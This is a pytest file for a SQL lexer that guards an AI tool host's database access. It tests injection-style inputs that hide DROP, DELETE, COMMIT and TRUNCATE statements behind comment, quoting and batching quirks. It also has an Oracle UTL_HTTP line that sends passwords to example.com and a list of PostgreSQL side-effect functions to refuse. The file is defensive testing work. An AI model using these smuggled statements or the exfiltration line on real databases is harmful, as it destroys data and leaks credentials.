# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (c) 2026 Satlyst
"""The SQL lexer against text written to make it disagree with the database.

Each case is something a server reads differently from a naive lexer: where the lexer sees
one harmless statement, the server would see several. The lexer must split the text as the
server does, or refuse it.
"""

from __future__ import annotations

import pytest

from mcp_for_qgis_host.sqltext import (
    SqlLexError,
    calls,
    classify,
    embedded_statements,
    escapes_transaction,
    pg_side_effect,
    split_statements,
    tokenize,
)

# Pure Python, but only the QGIS CI jobs collect this package's tests (see conftest.py).
pytestmark = pytest.mark.qgis


def words(sql: str, dialect: str = "postgres") -> list[str]:
    return [t.low for t in tokenize(sql, dialect) if t.kind == "word"]  # type: ignore[arg-type]


# ----------------------------------------------------------------------------------------
# Comments
# ----------------------------------------------------------------------------------------


def test_postgres_ends_a_line_comment_at_a_carriage_return() -> None:
    assert split_statements("select 1 -- x\r; drop table t", "postgres") == [
        "select 1 -- x",
        "drop table t",
    ]
    assert len(split_statements("select 1 -- x\r\n; drop table t", "postgres")) == 2
    # A form feed is white space, not a line end: the comment runs on.
    assert len(split_statements("select 1 -- x\f; drop table t", "postgres")) == 1
    # The audited bypass: one statement to the old lexer, four to the server once wrapped.
    with pytest.raises(SqlLexError):
        split_statements(
            "SELECT 1) AS q -- \r; COMMIT; DROP TABLE t; SELECT * FROM (SELECT 1", "postgres"
        )


@pytest.mark.parametrize("dialect", ["sqlite", "mssql", "generic"])
def test_a_lone_carriage_return_in_a_comment_is_refused_elsewhere(dialect: str) -> None:
    # SQLite ends the comment only at a line feed; another server may end it at the return.
    with pytest.raises(SqlLexError, match="carriage return"):
        split_statements("select 1 -- x\r; drop table t", dialect)  # type: ignore[arg-type]
    assert len(split_statements("select 1 -- x\r\n; select 2", dialect)) == 2  # type: ignore[arg-type]


def test_block_comments_nest_only_where_the_server_nests_them() -> None:
    hidden = "/* /* */ drop table t; */ select 1"
    assert [classify(p, "postgres").verb for p in split_statements(hidden, "postgres")] == [
        "select"
    ]
    assert [classify(p, "mssql").verb for p in split_statements(hidden, "mssql")] == ["select"]
    # SQLite closes at the first */: the DROP is real.
    assert classify("/* /* */ drop table t --*/", "sqlite").verb == "drop"
    # "/*/" inside a SQLite comment closes it.
    assert classify("/* a /*/ drop table t", "sqlite").verb == "drop"
    # Oracle and HANA: hidden by one reading, run by the other, so refused.
    with pytest.raises(SqlLexError, match="ambiguous"):
        classify("/* /* */ drop table t --*/ select 1", "generic")
    assert classify("/* plain */ select 1", "generic").verb == "select"


@pytest.mark.parametrize(
    "sql",
    [
        "select 1 /* never closed",
        "select 1 /* /* closed once */",
        "select 'never closed",
        'select "never closed',
        "select $a$ never closed $b$",
        "select E'never closed\\'",
    ],
)
def test_unterminated_text_is_refused(sql: str) -> None:
    with pytest.raises(SqlLexError):
        tokenize(sql, "postgres")


# ----------------------------------------------------------------------------------------
# Strings and identifiers
# ----------------------------------------------------------------------------------------


def test_a_nul_character_is_refused() -> None:
    # The client library sends a C string: the server would see only "drop table t ".
    with pytest.raises(SqlLexError, match="NUL"):
        split_statements("drop table t \x00 where nothing", "postgres")


def test_backslash_before_a_quote_is_refused_on_postgres() -> None:
    # One string with standard_conforming_strings on; a string, COMMIT and DROP with it off.
    with pytest.raises(SqlLexError, match="standard_conforming_strings"):
        split_statements("SELECT 'a\\'' ; COMMIT; DROP TABLE t; --'", "postgres")
    with pytest.raises(SqlLexError, match="standard_conforming_strings"):
        tokenize("select 'C:\\data\\'", "postgres")
    # The same text under either setting: allowed.
    assert len(tokenize("select 'C:\\data\\x', E'it\\'s', 'it''s'", "postgres")) == 6
    assert split_statements("select E'a\\'; select 2'", "postgres") == ["select E'a\\'; select 2'"]


def test_escape_strings_exist_only_on_postgres() -> None:
    # SQLite reads e'a\' as a column and a complete string: the DELETE is a statement.
    parts = split_statements("select e'a\\' from t; delete from t; --'", "sqlite")
    assert parts == ["select e'a\\' from t", "delete from t"]


def test_dollar_quotes_exist_only_on_postgres() -> None:
    sql = "select $a$ ; $b$ ; $a$; select 2"
    assert len(split_statements(sql, "postgres")) == 2
    assert len(split_statements("select $é$ ; $é$; select 2", "postgres")) == 2
    assert split_statements("select $$a$$$$b$$", "postgres") == ["select $$a$$$$b$$"]
    assert words("select a$b$ ; x") == ["select", "a$b$", "x"]  # $ inside a name is no quote
    # Oracle and HANA have no dollar quoting: nothing is hidden.
    assert len(split_statements("select 1 $$; drop table t; $$", "generic")) == 3


def test_unicode_escapes_and_odd_characters() -> None:
    assert len(split_statements("select U&'d\\0061t''a; x' ; select U&\"d;\"", "postgres")) == 2
    # A no-break space is part of a name to the server, not white space.
    assert words("select\u00a0x from t") == ["select\u00a0x", "from", "t"]
    assert words("select 1e'x'") == ["select"]  # E'x' after the number 1
    # U+0085 and U+2028 do not end a comment.
    assert len(split_statements("select 1 -- a\u0085; drop table t\u2028; x", "postgres")) == 1


def test_sql_server_brackets_and_oracle_quotes() -> None:
    # [x]]'y] is one name on SQL Server; the old lexer saw a string start and hid the DROP.
    assert len(split_statements("select [x]]'y] ; drop table t --'", "mssql")) == 2
    assert split_statements("select [a;b] from [t;1]", "sqlite") == ["select [a;b] from [t;1]"]
    with pytest.raises(SqlLexError, match="q'"):
        tokenize("select q'[it's]' from dual", "generic")


@pytest.mark.parametrize("sql", ["select 1)", "select (1", "select (1; select 2))"])
def test_unbalanced_parentheses_are_refused(sql: str) -> None:
    with pytest.raises(SqlLexError, match="Unbalanced"):
        split_statements(sql, "postgres")


def test_a_semicolon_inside_parentheses_does_not_split() -> None:
    rule = "create rule r as on insert to t do (insert into a values (1); notify x)"
    assert split_statements(rule + "; select 1", "postgres") == [rule, "select 1"]


def test_a_sqlite_trigger_body_stays_whole() -> None:
    trigger = (
        "create trigger tr after insert on t begin update t set n = "
        "(case when n then 2 end); delete from u where a = new.n; end"
    )
    assert split_statements(trigger + "; select 1;", "sqlite") == [trigger, "select 1"]
    temp = "create temp trigger tr after delete on t begin select 1; end"
    assert split_statements(temp, "sqlite") == [temp]
    assert classify(trigger, "sqlite").verb == "create"


# ----------------------------------------------------------------------------------------
# Classification
# ----------------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("sql", "reads", "loss", "action"),
    [
        ("with a as (select 1) delete from t", False, "DELETE", "delete"),
        ("with a as (select 1) delete from t where id in (select * from a)", False, None, "delete"),
        ("with recursive a(n) as (select 1) update t set x = 1", False, "UPDATE", "update"),
        ("with x as (delete from a returning *) select * from x", False, "DELETE", "select"),
        ("with x as (delete from a where b returning *) select * from x", False, None, "select"),
        ("with x as (select 1) select * from x", True, None, "select"),
        ("explain analyze delete from t", False, "DELETE", "delete"),
        ("explain (analyze, verbose) delete from t", False, "DELETE", "delete"),
        ("explain analyze with a as (select 1) delete from t", False, "DELETE", "delete"),
        ("truncate t", False, "TRUNCATE", "truncate"),
        ("explain delete from t", True, None, "delete"),
        ("explain analyze select 1", True, None, "select"),
        ("select * from t for update", False, None, "select"),
        ("insert into t values (1) on conflict (id) do update set a = 1", False, None, "insert"),
    ],
)
def test_classify_looks_through_with_and_explain(
    sql: str, reads: bool, loss: str | None, action: str
) -> None:
    st = classify(sql, "postgres")
    assert st.reads_only is reads and st.action == action
    assert (st.data_loss is None) if loss is None else (loss in (st.data_loss or ""))


def test_counted_statements() -> None:
    assert classify("with a as (select 1) delete from t where true", "postgres").dml
    assert classify("replace into t values (1)", "sqlite").dml
    assert not classify("explain analyze delete from t", "postgres").dml
    assert not classify("select 1", "postgres").dml


@pytest.mark.parametrize(
    ("sql", "reads"),
    [
        ("pragma user_version", True),
        ("pragma user_version(7)", False),
        ("pragma user_version = 7", False),
        ("pragma table_info(basins)", True),
        ("pragma main.table_info('basins')", True),
        ("pragma journal_mode", True),
        ("pragma journal_mode(wal)", False),
        ("pragma writable_schema", False),
        ("pragma optimize", False),
    ],
)
def test_only_reporting_pragmas_are_read_only(sql: str, reads: bool) -> None:
    assert classify(sql, "sqlite").reads_only is reads


@pytest.mark.parametrize(
    ("sql", "reads"),
    [
        ("select replace(name, 'a', 'b') from t", True),
        ("with x as (select replace(a, 'x', 'y') as a from t) select * from x", True),
        ("replace into t values (1)", False),
        ("insert or replace into t values (1)", False),
        ("with x as (select 1) replace into t select * from x", False),
    ],
)
def test_replace_is_a_write_only_as_a_statement(sql: str, reads: bool) -> None:
    assert classify(sql, "sqlite").reads_only is reads


@pytest.mark.parametrize(
    ("sql", "dialect", "control"),
    [
        ("commit", "postgres", True),
        ("set transaction read write", "postgres", True),
        ("set session characteristics as transaction read write", "postgres", True),
        ("select 1 from t where a in (select 2) rollback", "postgres", True),
        ("select 1 union all select 2 commit", "postgres", True),
        ("select set_config('a', 'b', true) savepoint", "postgres", True),
        ("create temp table x (a int) on commit drop", "postgres", False),
        ("select case when a then 1 end, 'commit' as \"rollback\" from t", "postgres", False),
        ("update t set session = 1 where id = 2", "postgres", False),
        ("insert or rollback into t values (1)", "sqlite", False),
        (
            "create trigger tr before insert on t begin select raise(abort, 'no'); end",
            "sqlite",
            False,
        ),
    ],
)
def test_transaction_words_anywhere(sql: str, dialect: str, control: bool) -> None:
    assert classify(sql, dialect).transaction_control is control  # type: ignore[arg-type]


@pytest.mark.parametrize(
    ("sql", "targets"),
    [
        ("insert into public.pts (a) select a from other", [("public", "pts")]),
        ('update only "Hydro"."Basin" b set a = 1 from x where x.id = b.id', [("Hydro", "Basin")]),
        ("delete from pts using other o where o.id = pts.id", [(None, "pts")]),
        (
            "with d as (delete from a returning *) insert into b select * from d",
            [(None, "a"), (None, "b")],
        ),
        ("truncate table only a, s.b cascade", [(None, "a"), ("s", "b")]),
        ("drop table if exists a, s.b", [(None, "a"), ("s", "b")]),
        ("alter table if exists only s.a add column x int", [("s", "a")]),
        ("drop materialized view mv", [(None, "mv")]),
        ("select * from a for update of a", []),
        ("select a from b where c in (select d from e)", []),
        ("insert into a values (1) on conflict do update set x = 2", [(None, "a")]),
        ("explain delete from a", []),
        ("explain analyze delete from a", [(None, "a")]),
    ],
)
def test_write_targets(sql: str, targets: list[tuple[str | None, str]]) -> None:
    assert classify(sql, "postgres").write_targets == targets


def test_dropped_schemas_and_sqlite_files() -> None:
    assert classify('drop schema if exists a, "B" cascade', "postgres").drops_schemas == ["a", "B"]
    assert classify("vacuum into '/tmp/it''s.gpkg'", "sqlite").files == ["/tmp/it's.gpkg"]
    assert classify("vacuum main into '/tmp/x.gpkg'", "sqlite").files == ["/tmp/x.gpkg"]
    assert classify("vacuum", "sqlite").files == []
    assert classify("attach database '/tmp/x.db' as o", "sqlite").files == ["/tmp/x.db"]
    assert classify("attach '/tmp/x.db' as o", "sqlite").files == ["/tmp/x.db"]
    # A target built by an expression cannot be checked.
    assert classify("attach database '/tmp/' || 'x.db' as o", "sqlite").files == [None]
    assert classify("vacuum into (select path from p)", "sqlite").files == [None]
    assert classify("select 1", "sqlite").files == []


# ----------------------------------------------------------------------------------------
# Databases with no server-side guard: stricter rules, from each vendor's grammar
# ----------------------------------------------------------------------------------------

#: Queries each vendor's documentation gives as plain reads: they must stay reads.
MSSQL_READS = [
    "SELECT TOP (10) [name], [object_id] FROM sys.tables WITH (NOLOCK) ORDER BY [name]",
    "SELECT geom.STArea() AS area, geom.STAsText() FROM dbo.parcels WHERE geom.STIsValid() = 1",
    "WITH cte AS (SELECT id, ROW_NUMBER() OVER (ORDER BY id) AS n FROM dbo.t) "
    "SELECT * FROM cte WHERE n <= 5",
    "SELECT a FROM t1 UNION ALL SELECT a FROM t2 EXCEPT SELECT a FROM t3",
    "SELECT * FROM t WHERE a IN (SELECT b FROM u) OPTION (USE HINT ('DISABLE_OPTIMIZER_ROWGOAL'))",
    "SELECT [set], [exec], [use] FROM [declare] WHERE [if] = 1",
    "SELECT IIF(a > 1, 'x', 'y'), CASE WHEN a = 1 THEN 2 ELSE 3 END FROM t",
    "SELECT * FROM t ORDER BY id OFFSET 10 ROWS FETCH NEXT 5 ROWS ONLY",
    "SELECT sp_id, xp_level FROM species FOR JSON PATH",
]
#: One "statement" to a splitter at semicolons; Transact-SQL sees more, or a write.
MSSQL_WRITES = {
    "SELECT 1 DROP TABLE dbo.parcels": "drop",
    "SELECT 1 EXEC('DROP TABLE dbo.parcels')": "EXEC",
    "SELECT 1 EXECUTE sp_executesql N'DELETE FROM dbo.parcels'": "EXECUTE",
    "SELECT * INTO dbo.copy FROM dbo.parcels": "into",
    "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=x;Trusted_Connection=yes;', 'DELETE FROM t')": (
        "OPENROWSET"
    ),
    "SELECT * FROM OPENQUERY(linked, 'UPDATE t SET a = 1')": "OPENQUERY",
    "SELECT * FROM OPENDATASOURCE('SQLNCLI', 'Data Source=x').db.dbo.t": "OPENDATASOURCE",
    "SELECT NEXT VALUE FOR dbo.ids": "NEXT VALUE FOR",
    "SELECT 1 WAITFOR DELAY '00:10:00'": "WAITFOR",
    "SELECT 1 DECLARE @x int SET @x = 1": "DECLARE",
    "SELECT 1 IF 1 = 1 SHUTDOWN": "IF",
    "SELECT 1 USE master": "USE",
    "SELECT 1 GRANT CONTROL TO public": "GRANT",
    "SELECT 1 BACKUP DATABASE gis TO DISK = 'x.bak'": "BACKUP",
    "SELECT 1 DBCC SHRINKDATABASE (gis)": "DBCC",
    "SELECT 1 KILL 52": "KILL",
    "SELECT 1 BULK INSERT dbo.t FROM 'f.csv'": "insert",
    "SELECT 1 TRUNCATE TABLE dbo.t": "truncate",
    "SELECT 1 MERGE dbo.t USING s ON 1 = 1 WHEN MATCHED THEN DELETE": "merge",
}


@pytest.mark.parametrize("sql", MSSQL_READS)
def test_sql_server_reads_stay_reads(sql: str) -> None:
    st = classify(sql, "mssql")
    assert st.reads_only and not st.batch and st.why_not_read is None, sql


@pytest.mark.parametrize(("sql", "word"), list(MSSQL_WRITES.items()))
def test_sql_server_writes_without_a_semicolon_are_seen(sql: str, word: str) -> None:
    st = classify(sql, "mssql")
    assert not st.reads_only, sql
    if word.isupper():
        assert st.why_not_read is not None and st.why_not_read.startswith(word), st.why_not_read


def test_sql_server_batches_are_read_as_the_server_reads_them() -> None:
    # No semicolon is needed between Transact-SQL statements.
    assert classify("SELECT 1 SELECT 2", "mssql").batch
    assert classify("SELECT a FROM t WHERE b IN (SELECT 1) SELECT 2", "mssql").batch
    assert not classify("SELECT 1 UNION SELECT 2 INTERSECT SELECT 2", "mssql").batch
    assert not classify("SELECT (SELECT 1), (SELECT 2)", "mssql").batch
    # Data loss and targets are found past the first statement, where db.execute looks.
    hidden = classify("SELECT 1 DROP TABLE dbo.parcels", "mssql")
    assert hidden.data_loss == "DROP TABLE deletes data"
    assert hidden.write_targets == [("dbo", "parcels")]
    assert classify("PRINT 'x' TRUNCATE TABLE dbo.t", "mssql").data_loss == (
        "TRUNCATE removes every row"
    )
    two = classify("UPDATE a SET x = 1 WHERE id = 1 DELETE FROM b", "mssql")
    assert two.data_loss == "DELETE without WHERE changes every row"
    assert two.write_targets == [(None, "a"), (None, "b")]
    # A WHERE in the next statement does not filter the one before it.
    assert classify("DELETE FROM b SELECT 1 WHERE 1 = 1", "mssql").data_loss is not None
    fine = "MERGE t USING s ON t.id = s.id WHEN MATCHED THEN UPDATE SET a = s.a"
    assert classify(fine + " WHEN NOT MATCHED BY SOURCE THEN DELETE", "mssql").data_loss is None
    filtered = "UPDATE a SET x = 1 WHERE id = 1 DELETE FROM b WHERE id = 2"
    assert classify(filtered, "mssql").data_loss is None
    trigger = "CREATE TRIGGER tr ON t AFTER INSERT, UPDATE, DELETE AS IF UPDATE(a) PRINT 'x'"
    assert classify(trigger, "mssql").data_loss is None
    # Other databases keep their own reading: one statement ends at its semicolon.
    assert classify("select 1 drop table t", "postgres").data_loss is None


#: Reads from Oracle's and SAP HANA's SQL references.
ORACLE_READS = [
    "SELECT SDO_GEOM.SDO_AREA(c.shape, 0.005) FROM cola_markets c WHERE c.name = 'cola_a'",
    "SELECT * FROM t WHERE ROWNUM <= 10 ORDER BY id",
    "WITH d AS (SELECT deptno, COUNT(*) n FROM emp GROUP BY deptno) SELECT * FROM d",
    "SELECT DBMS_LOB.SUBSTR(doc, 100, 1), DBMS_RANDOM.VALUE FROM docs",
    "SELECT a FROM t1 MINUS SELECT a FROM t2",
    'SELECT "FUNCTION", function FROM landuse CONNECT BY PRIOR id = parent_id',
    "SELECT s.currval FROM dual",
]
ORACLE_WRITES = {
    "SELECT * FROM emp WHERE deptno = 10 FOR UPDATE OF sal NOWAIT": "FOR UPDATE",
    "SELECT emp_seq.NEXTVAL FROM dual": "NEXTVAL",
    "WITH FUNCTION wipe RETURN NUMBER IS PRAGMA AUTONOMOUS_TRANSACTION; BEGIN "
    "EXECUTE IMMEDIATE 'TRUNCATE TABLE emp'; RETURN 1; END; SELECT wipe FROM dual": (
        "WITH FUNCTION"
    ),
    "SELECT DBMS_XMLGEN.GETXML('select 1 from dual') FROM dual": "DBMS_XMLGEN",
    "SELECT UTL_HTTP.REQUEST('http://example.com/' || password) FROM users": "UTL_HTTP",
    "SELECT SYS.DBMS_SQL.OPEN_CURSOR FROM dual": "DBMS_SQL",
}
HANA_READS = [
    "SELECT shape.ST_Area(), shape.ST_AsWKT() FROM parcels WHERE shape.ST_IsValid() = 1",
    "SELECT TOP 10 * FROM t WITH HINT (NO_USE_OLAP_PLAN)",
    "SELECT a FROM t1 UNION DISTINCT SELECT a FROM t2",
    "SELECT * FROM t LIMIT 10 OFFSET 5",
]
HANA_WRITES = {
    "SELECT * FROM t WHERE id = 1 FOR UPDATE NOWAIT": "FOR UPDATE",
    "SELECT * FROM t FOR SHARE LOCK": "FOR SHARE",
    "SELECT ids.NEXTVAL FROM DUMMY": "NEXTVAL",
    "SELECT a INTO b FROM t": "",
}


@pytest.mark.parametrize(
    ("dialect", "sql"), [("oracle", q) for q in ORACLE_READS] + [("hana", q) for q in HANA_READS]
)
def test_oracle_and_hana_reads_stay_reads(dialect: str, sql: str) -> None:
    st = classify(sql, dialect)  # type: ignore[arg-type]
    assert st.reads_only and st.why_not_read is None, sql


@pytest.mark.parametrize(
    ("dialect", "sql", "word"),
    [("oracle", q, w) for q, w in ORACLE_WRITES.items()]
    + [("hana", q, w) for q, w in HANA_WRITES.items()],
)
def test_oracle_and_hana_selects_that_write_or_lock(dialect: str, sql: str, word: str) -> None:
    st = classify(sql, dialect)  # type: ignore[arg-type]
    assert not st.reads_only, sql
    assert word in (st.why_not_read or ""), (sql, st.why_not_read)


@pytest.mark.parametrize("dialect", ["mssql", "oracle", "hana", "generic"])
def test_only_select_and_with_start_a_read_without_a_server_guard(dialect: str) -> None:
    for sql in (
        "EXPLAIN PLAN FOR SELECT * FROM t",  # Oracle and HANA write a plan table
        "VALUES (1)",
        "SHOW TABLES",
        "DESCRIBE t",
        "PRAGMA table_info(t)",
        "CALL p()",
        "BEGIN NULL; END",
        "DO BEGIN SELECT 1 FROM DUMMY; END",
        "LOCK TABLE t IN EXCLUSIVE MODE",
    ):
        assert not classify(sql, dialect).reads_only, (dialect, sql)  # type: ignore[arg-type]
    assert classify("select 1 from dual", dialect).reads_only  # type: ignore[arg-type]
    # Oracle and HANA lex like the unknown database: no nested comments, no q-quotes.
    if dialect != "mssql":
        with pytest.raises(SqlLexError):
            tokenize("select q'[x]' from dual", dialect)  # type: ignore[arg-type]
        with pytest.raises(SqlLexError):
            classify("/* /* */ drop table t --*/ select 1", dialect)  # type: ignore[arg-type]


# ----------------------------------------------------------------------------------------
# PostgreSQL functions a read-only transaction does not stop
# ----------------------------------------------------------------------------------------


def test_calls_are_names_before_a_parenthesis() -> None:
    sql = 'select public."Dblink_Exec" (\'x\', $$y$$), st_area(g), nextval, "set_config" from t'
    assert calls(tokenize(sql, "postgres")) == ["dblink_exec", "st_area"]
    refused = "dblink DBLINK_EXEC dblink_send_query lo_export pg_read_file set_config"
    for name in (refused + " pg_advisory_lock pg_terminate_backend query_to_xml").split():
        assert pg_side_effect(name), name
    # The server refuses nextval and setval itself; ordinary functions are not listed.
    allowed = "nextval setval st_area now random count currval pg_sleep current_setting"
    for name in (allowed + " st_buffer generate_series dblinks lo_get").split():
        assert pg_side_effect(name) is None, name
    assert escapes_transaction("dblink_exec") and escapes_transaction("lo_export")
    assert not escapes_transaction("set_config") and not escapes_transaction("pg_read_file")


def test_quoted_statements_are_looked_into_but_plain_text_is_not() -> None:
    routed = (
        "select * from pgr_dijkstra('select id, source, target, set_config(''a'', ''b'', "
        "false) from ways', 1, 2)"
    )
    inner = embedded_statements(tokenize(routed, "postgres"), "postgres")
    assert len(inner) == 1 and "set_config" in calls(inner[0])
    nested = "select f('select g(''select lo_import(x)'')')"
    found = [calls(t) for t in embedded_statements(tokenize(nested, "postgres"), "postgres")]
    assert found == [["g"], ["lo_import"]]
    plain = "select 1 where d like 'nextval(%' or d = 'set_config(x)' or note = 'selected (a)'"
    assert embedded_statements(tokenize(plain, "postgres"), "postgres") == []
